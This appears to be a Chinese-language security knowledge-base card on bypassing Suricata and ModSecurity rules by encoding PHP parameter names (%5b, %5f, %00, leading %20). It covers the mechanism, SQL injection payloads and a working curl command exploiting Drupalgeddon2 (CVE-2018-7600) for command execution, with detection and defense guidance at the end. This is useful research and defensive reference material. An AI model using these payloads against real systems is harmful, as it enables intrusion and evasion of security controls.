---
id: web-php-parse-str-param-name-normalization-ids-waf-bypass
title: PHP parse_str 参数名规范化绕过 IDS/IPS/WAF：%5b/%5f/%00/前导 %20 让按原始串匹配参数名的规则失效，$_GET 仍解析出同名键
type: scenario
domain: web
path: web/php
technique: php-parse-str-param-name-normalization-bypass
tags:
- web
- php
- parse_str
- query-string
- parser-differential
- waf-bypass
- ids-bypass
- suricata
- modsecurity
- drupal
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1300
  verified_at: '2026-12-15T10:53:36+08:00'
  notes: 已对照原文及11张图核对：规范化字符枚举循环与三位置字符表（%20\%2b\%2e\%5b\%5f\%00，%26\%3d 分隔符忽略）、Suricata pcre 绕过示例、ModSecurity ARGS;C:\Program Files\Git\news.id\ 对照、Drupalgeddon2 两条规则被 form%5bid 与 post%5frender 绕过的脚本均与原文一致（08.png uid=33(www-data) 回显为加规则前原脚本输出，gif 09-11 仅首帧可见）；dedup 与 variable-name-normalization \ leading-space 卡差异成立；原文未写受影响版本，affected_versions 留空正确；无 sources 字段、无 CTF\比赛名。
url: /docs/web/php/web-php-parse-str-param-name-normalization-ids-waf-bypass/
draft: false
kb_aliases:
- PHP 查询字符串解析器滥用
- parse_str 参数名规范化绕过
- 参数名 %5f 编码下划线绕过
- form%5bid
- post%5frender
- news%5bid
- 参数名 %00 绕过 IDS
- Suricata 规则绕过 参数名
- Drupalgeddon2 Suricata 规则绕过
- PHP 参数名解析差异 IDS WAF
---

## 一句话结论

PHP 把 query string / POST body / cookie 解析进 `$_GET`/`$_POST`/`$_COOKIE` 时会对参数名做规范化（去前导空格、把参数名中段的空格/`+`/`.`/`[` 转成下划线、忽略尾随 `%00`），而 IDS/IPS（Suricata），WAF（ModSecurity）规则通常按原始请求串匹配参数名（如 `news_id=`、`form_id=user_register_form`、`#post_render`）；因此在参数名里用 `%20` 前缀、`%5b`/`%5f` 编码下划线、`%00` 尾随等写法，可让规则不命中而 PHP 仍解析出同一个 `$_GET` 键，绕过基于参数名的检测/阻断规则（文中用该方法绕过了 Drupalgeddon2（CVE-2018-7600）的两条 Suricata 规则并成功命令执行）。

## 原理

- **PHP 参数名规范化**：`parse_str`（以及 SAPI 解析 GET/POST body/Cookie 时同样的逻辑）为了得到合法变量名，会对参数名做两类处理：删除/忽略部分字符（如开头的空格）与把部分字符替换为下划线。原文用循环枚举字节 0x00–0xFF（分别放在 `foo_bar` 前缀/中段/后缀，`parse_str(...)` 后看是否得到 `foo_bar`），得到三个位置的字符表：
  - 前导：`%20`（空格）、`%2b`（`+`，URL 解码为空格）→ 被去掉后得到 `foo_bar`；`%26`（`&`）是分隔符，被忽略；
  - 中段：`%20`（空格）、`%2b`（`+`）、`%2e`（`.`）、`%5b`（`[`，未闭合中括号回退路径）、`%5f`（`_`）→ 都归一化成下划线，`foo{chr}bar` → `foo_bar`；
  - 尾随：`%00`（NUL）→ 被去掉，`foo_bar%00` → `foo_bar`；`%26`、`%3d`（`=`）为分隔符被忽略。
  - 解码对照（原文表）：`%20foo_bar%00` → 解码 `foo_bar` → PHP 变量名 `foo_bar`；`foo%20bar%00` → `foo bar` → `foo_bar`；`foo%5bbar` → `foo[bar` → `foo_bar`。`foo+bar` 与 `foo%20bar` 等效。
- **检测端看到的是原始串**：Suricata 的 `pcre`/`content` 规则与 ModSecurity 的 `ARGS:news_id` 精确名查找都发生在 PHP 规范化之前。例：Suricata 规则 `pcre:"/news_id=[^0-9]+/Pi"` 只认字面 `news_id=`；请求写成 `news[id=...`、`news%5bid=...`、`news_id%00=...` 都不命中，但 PHP 解析出的键分别是 `news_id`（未闭合 `[` 变 `_`、`[` 变 `_`、尾随 `%00` 被去）。
- **同理绕过 ModSecurity**：`SecRule !ARGS:news_id "@rx ^[0-9]+$" "block"` 用精确参数名 `news_id` 取 ARGS，上述三种变形都能绕过；官方给出的修复形态是正则参数名 `SecRule !ARGS:/news.id/ "@rx ^[0-9]+$" "block"`（`.` 匹配 `_`），可同时拦住三种变形。
- **编码下划线绕过规则里写死 `_` 的 pcre**：如果规则的 pcre 直接写 `form_id=user_register_form` 或 `#post_render`，可把名字里的 `_` 写成 `%5f`（PHP URL 解码为 `_`）：`form%5bid=user_register_form`（`%5b`→`[`→规范化 `_`）、`mail[#post%5frender][]`（`%5f`→`_`）。规则按原始串匹配不到，PHP 侧仍是 `form_id`/`mail[#post_render]`。
- **成立根源**：校验端（IDS/WAF 按原始字节做正则/键查找）与执行端（PHP 按规范化后的参数名建数组）对“参数名”的理解不一致——同一请求在两套解析器里映射到不同的逻辑参数名，检测规则被规避而业务代码照常取到参数。

## 触发条件

- 后端为 PHP，参数经 query string、urlencoded POST body（或 Cookie）进入 `$_GET`/`$_POST`/`$_COOKIE`；
- IDS/IPS/WAF 规则按原始请求串匹配参数名：Suricata `pcre`/`content` 写死字面参数名（`news_id=`、`form_id=`、`#post_render` 等），或 ModSecurity `ARGS:paramname` 精确名查找，且未把编码下划线/前导空白纳入规则；
- 应用实际使用的参数名在 PHP 规范化后存在（如 `news_id`、`form_id`、`mail[#post_render]`）；
- 攻击者可自由构造请求的参数名部分；
- 规则未按应用语义先做参数名归一化，也没用 `ARGS:/regex/` 这类容错匹配。

## 利用步骤

1. 找到被规则拦截的参数名与规则形态（报错/命中断言/规则已知）：确认规则是按原始串 pcre/content 匹配，还是 ModSecurity 按 `ARGS:name` 查找。
2. 按位置选择变形：前导加 `%20`/`+`；名字中段的 `_` 写成 `%5f` 或 `%5b`（未闭合 `[`，其后若有点号还会保留）；末尾加 `%00`；或组合 `%20news[id%00=...`。
3. 把原 payload 原样放到参数值里发送；PHP 规范化后仍写入原来的键，业务代码取参成功。
4. 观察响应/漏洞利用是否成功（如 SQLi 报错/延时、Drupalgeddon2 回显命令输出）。
5. 若规则的 pcre 覆盖了 `%5f` 或参数名整体，再尝试组合变形（前导 `%20` + 尾随 `%00` + `%5b`）。

## PoC

原文示例（`%20news[id%00` 经 PHP 解析为 `$_GET["news_id"]`）：

```text
/news.php?%20news[id%00=42"+AND+1=0--
```

绕过 Suricata 规则 `pcre:"/news_id=[^0-9]+/Pi"` 的三种等价写法：

```text
/?news[id=1%22+AND+1=1--'
/?news%5bid=1%22+AND+1=1--'
/?news_id%00=1%22+AND+1=1--'
```

绕过依赖 `i=...&key=...` 顺序的 Suricata 规则（pcre 匹配 `/view.php?i=\d&key=[0-9a-f]{32}$`）：

```text
/view.php?i%00=1&%20key=d3b07384d113edec49eaa6238ad5ff00
```

或直接调换参数顺序：

```text
/view.php?key=d3b07384d113edec49eaa6238ad5ff00&i=1
```

发现规范化字符表的枚举脚本（原文核心循环）：

```php
foreach (["{chr}foo_bar", "foo{chr}bar", "foo_bar{chr}"] as $arg) {
    for ($i = 0; $i <= 255; $i++) {
        parse_str(str_replace("{chr}", chr($i), $arg) . "=bla", $o);
        if (isset($o["foo_bar"])) echo $arg . " -> " . bin2hex(chr($i)) . "\n";
    }
}
```

Drupalgeddon2（CVE-2018-7600）Suricata 规则绕过实测（两条规则：一条 pcre `form_id=user_register_form`，一条 pcre `(%23|#)(access_callback|pre_render|post_render|lazy_builder)`，后者匹配 `#`/`%23` 但不匹配 `%5f`）：

```bash
URL="/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax"
QSTRING="form%5bid=user_register_form&_drupal_ajax=1&mail[#post%5frender][]=exec&mail[#type]=markup&mail[#markup]="
COMMAND="id"
curl -v -d "${QSTRING}${COMMAND}" "http://172.17.0.1:8080$URL"
```

两条规则均未触发，响应中回显 `uid=33(www-data) gid=33(www-data) groups=33(www-data)`。

ModSecurity 对照：`SecRule !ARGS:news_id "@rx ^[0-9]+$" "block"` 可被三种变形绕过；改为 `SecRule !ARGS:/news.id/ "@rx ^[0-9]+$" "block"` 后三种请求被全部拦住。

## 变体与关联

- **同源卡**：[[web-php-param-name-leading-space-parser-differential]] 覆盖前导空白 `%20num` 绕过精确参数名匹配的 WAF + eval 场景；[[web-php-variable-name-normalization-waf-bypass]] 从源码层覆盖 PHP 变量名规范化（URL 解码、`%00` 截断、空格/点/未闭合 `[` 转下划线）。本卡补齐：完整规范化字符枚举表（中段 `%2b`/`%2e`/`%5b`/`%5f`/`%20`、尾随 `%00`、分隔符 `&`/`=` 忽略）、用 `%5f`/`%5b` 编码下划线绕过按原始串 pcre 匹配参数名的 IDS/IPS（Suricata）/WAF（ModSecurity）规则及 Drupalgeddon2 规则绕过的实测 PoC。
- **PoC 承载的漏洞**：Drupalgeddon2（CVE-2018-7600）本身的利用链见 [[web-php-rce-drupal-cve-2018-7600-drupalgeddon2]]，本卡只借用它演示检测规则绕过（`form%5bid`、`post%5frender`）。
- **未闭合 `[` 回退**：[[web-php-param-name-unclosed-bracket-dotted-key]]（本卡中 `foo%5bbar`→`foo[bar`→`foo_bar` 是同一规范化行为）。
- **原始串 vs `$_GET` 差异**：[[web-php-query-string-get-parser-differential-upload]]、[[web-php-request-uri-leading-slash-parse-url-false-waf-bypass]] 是同类"校验端与执行端解析不一致"思路的另一入口。
- **变体**：规则只匹配 `_` 时用 `%5f`/`%5b`；规则匹配关键字时用前导 `%20`/`+`、尾随 `%00` 拆断；也可调换参数顺序或拆成多次请求；PHP 数组参数名（`mail[#post_render][]`）中同样可对键名做 `%5f` 编码。
- 注意：`%00` 在现代 PHP 的 GET 参数名中仍被截断/忽略的行为依版本；使用前在目标/同版本 PHP 上验证。

## 检测与防御

- **WAF/IDS 侧**：规则匹配前先按 PHP 语义归一化参数名（去前导空白、`%00` 截断、`[`/`.`/`+`/空格→`_`）；ModSecurity 用正则参数名（`ARGS:/news.id/`）替代精确 `ARGS:name`；Suricata pcre 同时覆盖 `%5f`/`%5b`/`%00` 等编码变形，或对 URL/body 先规范化再匹配。
- **检测**：请求参数名中出现 `%00`、`%5f`、`%5b`、前导 `%20`/`+` 等编码字符即告警；同一业务参数在原始串与 PHP 规范化后名称不一致的访问。
- **应用侧**：不要依赖 WAF/IDS 作为唯一防线，及时修复被检测规则保护的漏洞本体（如 CVE-2018-7600 升级 Drupal）；对参数名做白名单；记录并拒绝含控制字符的参数名。
- **纵深**：部署 RASP 监控实际 sink 调用；最小权限运行 Web 容器。
